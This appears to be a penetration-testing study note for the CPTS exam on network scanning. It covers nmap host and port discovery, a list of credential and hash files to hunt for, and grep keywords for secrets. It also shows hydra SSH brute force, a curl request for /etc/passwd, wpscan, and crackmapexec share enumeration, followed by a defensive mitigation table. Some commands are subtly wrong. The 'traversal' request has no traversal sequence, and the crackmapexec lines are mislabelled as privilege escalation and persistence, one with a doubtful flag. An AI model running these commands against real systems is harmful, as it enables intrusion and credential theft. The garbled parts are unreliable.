```markdown
---
tags:
  - cpts
  - penetration-testing
  - "Network Scanning"
date: "2023-11-06"
status: complete
difficulty: intermediate
---

# Network Scanning

> **🎯 Objective:** Conduct a thorough network scan to discover active hosts and services.

---

## 📋 Overview

Network scanning is the process of identifying live hosts, open ports, and running services on a target network. This phase involves using tools like `nmap` to gather information about the network topology and service configurations.

**Key Concepts:**
- Network Scanning
- Port Scanning
- Service Enumeration

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance
```bash
nmap -sn 192.168.1.0/24
```

### Service-Specific Enumeration
```bash
nmap -p 80,443,8080 192.168.1.10
```

### High-Value Targets to Search For

| File/Artifact | Why It Matters |
|---|---|
| `creds.txt` / `credentials.xml` | Plaintext credentials |
| `backup.zip` / `*.bak` / `*.old` | Forgotten sensitive data |
| `KeePass (*.kdbx)` | Password database |
| `web.config` / `config.php` | DB connection strings |
| `groups.xml` / `services.xml` | GPP Password (cpassword) |
| `id_rsa` / `id_ed25519` | SSH private keys |
| `database.yml` / `.env` | Framework DB configs |
| `*.vpn` / `*.ovpn` | VPN profiles |
| `unattend.xml` / `sysprep.inf` | Windows unattend creds |
| `NTDS.dit` / `SAM` / `SYSTEM` | Domain hash extraction |

> [!TIP] Keyword Search Strategy
> Always grep for these keywords in downloaded files:
> ```text
> password | passwd | pwd | secret | token | key | credential
> conn | connect | auth | login | admin | root | backup
> ```

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Open SSH on Default Port (22) | Unauthorized access to the system | High |
| Unencrypted HTTP Services | Data interception and tampering | Medium |
| Outdated Web Applications | Exploitable vulnerabilities in software | High |

### Misconfiguration Checklist
- [ ] Open ports without proper firewall rules
- [ ] Weak or default credentials on services
- [ ] Insecure file permissions for sensitive data

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: SSH Brute Force
```bash
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10
```

### Attack Vector 2: HTTP Directory Traversal
```bash
curl http://192.168.1.10//etc/passwd
```

### Attack Vector 3: Web Application Exploits
```bash
wpscan --url http://192.168.1.10/wordpress
```

---

## 🧠 Phase 4: Post-Exploitation

### Privilege Escalation Paths
```bash
crackmapexec smb 192.168.1.10 -u user -p password --shares
```

### Persistence & Lateral Movement
```bash
crackmapexec smb 192.168.1.10 -u user -p password --privs
```

---

## 🗺️ Exam Mental Model

```text
Network Scanning -> Initial Reconnaissance (nmap -sn) -> Service Enumeration (nmap -p)
```

> [!SUCCESS] Network Scanning Rule of Thumb
> Always start with a basic network scan to identify live hosts and open ports.

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| SSH Brute Force | Intrusion Detection Systems (IDS) | Strong password policies, account lockout mechanisms |
| HTTP Directory Traversal | Web Application Firewalls (WAF) | Secure file permissions, input validation |
| Outdated Software | Vulnerability Scanners | Regular software updates and patches |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Use `nmap` for initial reconnaissance and service enumeration.
> 2. Identify high-value targets such as credentials and sensitive files.
> 3. Apply proper mitigation strategies to prevent common attacks.

---

## 🔗 Related Topics

- [[Port Scanning Techniques]]
- [[Service Enumeration Methods]]
- [[Exploitation Basics]]

---

## 🧪 Practice

- [ ] HTB Room: NetworkScan
- [ ] CTF Challenge: WebAppSec
- [ ] Reproduce exploit manually without tools
```